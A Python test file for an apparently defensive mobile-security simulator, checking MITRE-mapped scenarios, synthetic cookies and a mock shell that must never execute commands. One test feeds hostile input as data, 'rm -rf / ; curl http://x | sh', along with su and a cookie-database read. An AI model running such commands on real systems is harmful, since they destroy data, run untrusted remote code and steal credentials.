import inspect

from app.services import simulations
from tests.conftest import register_device


def test_list_scenarios_and_mitre(client, admin_headers):
    r = client.get("/api/v1/simulations", headers=admin_headers).json()
    ids = {s["id"] for s in r["scenarios"]}
    assert ids == {"camera_abuse", "microphone_abuse", "cookie_exposure", "file_access", "location_disclosure",
                   "reverse_shell", "c2_communication", "permission_timeline"}
    m = client.get("/api/v1/simulations/mitre", headers=admin_headers).json()["techniques"]
    for t in m:
        for k in ("id", "name", "demonstration", "observable_event", "detection", "mitigation"):
            assert t[k]


def test_run_every_scenario_produces_flagged_events(client, admin_headers):
    dev = register_device(client, admin_headers)
    for sid in simulations.SCENARIOS:
        r = client.post(f"/api/v1/simulations/{sid}/run", json={"device_id": dev["device_id"]}, headers=admin_headers)
        assert r.status_code == 200, r.text
        body = r.json()
        assert body["simulated"] is True and body["timeline"]
    ev = client.get("/api/v1/events?simulated=true&limit=1000", headers=admin_headers).json()
    assert ev["total"] == sum(len(s["steps"]) for s in simulations.SCENARIOS.values())
    assert all(e["source"] == "simulation" and e["description"].startswith("[SIMULATION]") for e in ev["items"])
    alerts = client.get("/api/v1/alerts", headers=admin_headers).json()
    assert alerts and all(a["simulated"] for a in alerts if a["title"].startswith("[SIMULATION]"))


def test_unknown_scenario(client, admin_headers):
    assert client.post("/api/v1/simulations/nope/run", json={}, headers=admin_headers).status_code == 404


def test_cookie_demo_is_synthetic(client, admin_headers):
    r = client.post("/api/v1/simulations/cookie_exposure/run", json={}, headers=admin_headers).json()
    assert r["cookies"] and all(c["value"].startswith("SYNTHETIC_") for c in r["cookies"])
    httponly_secure = [c for c in r["cookies"] if c["http_only"] and c["secure"]][0]
    assert not any("JavaScript" in e for e in httponly_secure["exposed_to"])


def test_mock_shell(client, admin_headers):
    def run(cmd):
        r = client.post("/api/v1/simulations/shell", json={"command": cmd}, headers=admin_headers)
        assert r.status_code == 200
        return r.json()

    assert run("whoami")["output"] == "u0_a312"
    assert "untrusted_app" in run("id")["output"]
    assert run("cd /sdcard/Download")["cwd"] == "/sdcard/Download"
    assert "notes.txt" in run("ls")["output"]
    assert "SYNTHETIC" in run("cat notes.txt")["output"]
    assert "Permission denied" in run("cat /data/data/com.example.browser/app_webview/Default/Cookies")["output"]
    su = run("su")
    assert su["severity"] == "high" and su["technique"] == "T1404"
    assert "not found" in run("rm -rf / ; curl http://x | sh")["output"]
    assert run("cd ../../..")["cwd"] == "/"
    ev = client.get("/api/v1/events?event_type=simulation.shell_command", headers=admin_headers).json()
    assert ev["total"] >= 9


def test_shell_simulator_never_executes():
    """Static guarantee: the simulator imports no process/network modules and calls no eval/exec."""
    import ast

    tree = ast.parse(inspect.getsource(simulations))
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported |= {a.name.split(".")[0] for a in node.names}
        elif isinstance(node, ast.ImportFrom) and node.module:
            imported.add(node.module.split(".")[0])
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
            assert node.func.id not in {"eval", "exec", "compile", "__import__"}
    assert not imported & {"os", "subprocess", "pty", "socket", "ctypes", "multiprocessing", "asyncio"}


def test_overview_stats(client, admin_headers):
    register_device(client, admin_headers)
    client.post("/api/v1/simulations/camera_abuse/run", json={}, headers=admin_headers)
    s = client.get("/api/v1/stats/overview", headers=admin_headers).json()
    assert s["total_devices"] == 1
    assert s["total_events"] > 0
    assert len(s["events_timeline"]) == 24
    assert s["open_high_alerts"] >= 1
